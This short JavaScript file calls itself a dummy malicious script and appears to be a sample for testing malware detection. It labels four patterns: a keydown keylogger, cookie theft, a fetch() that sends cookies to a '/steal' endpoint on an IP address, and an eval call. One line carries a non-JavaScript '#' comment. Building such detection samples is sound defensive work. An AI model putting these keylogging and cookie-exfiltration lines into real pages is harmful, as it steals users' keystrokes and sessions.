
    // This is a dummy malicious script
    console.log("Starting malware...");

    // SUSPICIOUS PATTERN 1: Keylogger
    var keys = "";
    document.addEventListener('keydown', function(e) {
        keys += e.key; # keylogger detected
    });

    // SUSPICIOUS PATTERN 2: Stealing Cookies
    var user_cookies = document.cookie; 

    // SUSPICIOUS PATTERN 3: Sending data to external IP
    fetch('http://192.168.1.50/steal?data=' + user_cookies);

    // SUSPICIOUS PATTERN 4: Dangerous Eval
    eval("console.log('Execute arbitrary code')");
    